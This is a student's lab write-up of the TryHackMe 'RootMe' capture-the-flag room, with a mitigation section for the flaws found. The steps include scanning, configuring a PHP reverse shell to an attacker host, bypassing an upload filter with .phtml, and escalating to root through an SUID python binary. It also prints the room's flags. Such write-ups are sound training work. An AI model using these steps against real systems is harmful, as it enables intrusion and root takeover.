# Lab 5 – TryHackMe: RootMe

**Room:** https://tryhackme.com/room/rrootme
**Difficulty:** Easy
**Attacker machine:** TryHackMe AttackBox
**Target machine:** RootMe Lab Machine (IP is randomly assigned per session)

## 1. Target
RootMe is an Easy-rated TryHackMe room. It hosts a web application with an
insecure file upload form that allows remote code execution, and a
misconfigured SUID binary that allows privilege escalation to root.

## 2. Methodology
This walkthrough follows a standard penetration testing methodology:
1. **Reconnaissance** – identify open ports and running services
2. **Enumeration** – discover hidden web directories
3. **Exploitation** – bypass an upload filter to get a reverse shell
4. **Privilege Escalation** – abuse a misconfigured SUID binary to become root
5. **Reporting** – document findings and remediation

**Tools used:** nmap, gobuster, netcat, python2.7

## 3. Step-by-Step Walkthrough

### Step 1: Reconnaissance
\`\`\`bash
nmap -sC -sV <TARGET_IP>
\`\`\`
**Findings:** 2 open ports were found:
- `22/tcp` — OpenSSH 8.2p1 Ubuntu
- `80/tcp` — Apache httpd 2.4.41 (Ubuntu)

![nmap scan](screenshots/01-nmap.png)

### Step 2: Enumeration
\`\`\`bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt
\`\`\`
**Findings:** a hidden directory `/panel` was discovered, which turned out
to be a file upload form. An `/uploads` directory was also found, where
uploaded files are stored and served back to the browser.

![gobuster found /panel](screenshots/02-gobuster-panel-found.png)

### Step 3: Exploitation
Visiting `/panel` revealed a simple "Select a file to upload" form.

![upload page](screenshots/03-upload-page.png)

A PHP reverse shell (`php-reverse-shell.php`, bundled on the AttackBox) was
edited with the attacker's IP and a listening port:
\`\`\`bash
cp /usr/share/wordlists/SecLists/Web-Shells/laudanum-0.8/php/php-reverse-shell.php ~/Desktop/shell.php
sed -i "s/<placeholder_ip>/<ATTACKER_IP>/" ~/Desktop/shell.php
sed -i "s/port = <placeholder_port>/port = 4444/" ~/Desktop/shell.php
\`\`\`
Uploading it as `shell.php` was rejected with the message
**"PHP não é permitido!"** ("PHP not allowed"), showing the server
blacklists the `.php` extension.

![upload blocked](screenshots/04-upload-blocked.png)

**Bypass:** the file was renamed with a `.phtml` extension. Apache still
executes `.phtml` files as PHP, but this extension was not on the
server's blacklist:
\`\`\`bash
cp ~/Desktop/shell.php ~/Desktop/shell.phtml
\`\`\`
This upload succeeded with the message
**"O arquivo foi upado com sucesso!"** ("The file was uploaded successfully!")

![upload success](screenshots/05-upload-success.png)

A netcat listener was started beforehand:
\`\`\`bash
nc -lvnp 4444
\`\`\`
Clicking the resulting "Veja!" ("See!") link executed the uploaded
`.phtml` file, which triggered a reverse shell connection back to the
listener as the `www-data` user:

![reverse shell caught](screenshots/06-reverse-shell-caught.png)

The shell was stabilized into a full TTY:
\`\`\`bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
\`\`\`

The user flag was located and read:
\`\`\`bash
find / -name "user.txt" 2>/dev/null
cat /var/www/user.txt
\`\`\`
**user.txt flag:** `THM{y0u_g0t_a_sh3ll}`

### Step 4: Privilege Escalation
SUID binaries owned by root were enumerated:
\`\`\`bash
find / -user root -perm /4000 2>/dev/null
\`\`\`
Among a list of standard system binaries, `/usr/bin/python2.7` stood out
as unusual — general-purpose interpreters don't normally need the SUID
bit set, since it lets any user who can execute the binary run arbitrary
code with the file owner's (root's) privileges.

![SUID search](screenshots/07-suid-search.png)

This was exploited directly from the Python interactive shell:
\`\`\`bash
/usr/bin/python2.7
>>> import os
>>> os.setuid(0)
>>> os.system("/bin/bash")
\`\`\`
`os.setuid(0)` set the effective user ID to root before spawning a bash
shell, which inherited root privileges because the python2.7 binary itself
runs as root due to the SUID bit.
\`\`\`bash
whoami
# root
\`\`\`
The root flag was located and read:
\`\`\`bash
find / -name "root.txt" 2>/dev/null
cat /root/root.txt
\`\`\`
**root.txt flag:** `THM{pr1v1l3g3_3sc4l4t10n}`

![root flag](screenshots/08-root-flag.png)

## 4. Flags
| Flag | Value |
|---|---|
| Weird SUID file | `/usr/bin/python2.7` |
| user.txt | `THM{y0u_g0t_a_sh3ll}` |
| root.txt | `THM{pr1v1l3g3_3sc4l4t10n}` |

## 5. Vulnerabilities and Mitigation
| Vulnerability | Impact | Recommended Fix |
|---|---|---|
| Unrestricted file upload (extension blacklist bypass) | Remote code execution via alternate PHP-executable extensions (`.phtml`) | Use an allowlist of safe file types and validate actual file content (MIME type / magic bytes), not just the extension |
| SUID bit set on `/usr/bin/python2.7` | Any local user can escalate to root by setting their UID to 0 inside Python | Remove the SUID bit from general-purpose interpreters; audit SUID binaries regularly with `find / -perm -4000` |

## 6. Lessons Learned
Blacklist-based upload filters are easy to bypass by using alternate file
extensions that the web server still executes as code (e.g. `.phtml`,
`.php5`). SUID permissions should be applied only to binaries that
specifically require elevated privileges to function correctly — granting
SUID to a general-purpose interpreter like Python effectively hands root
access to anyone who can run it.
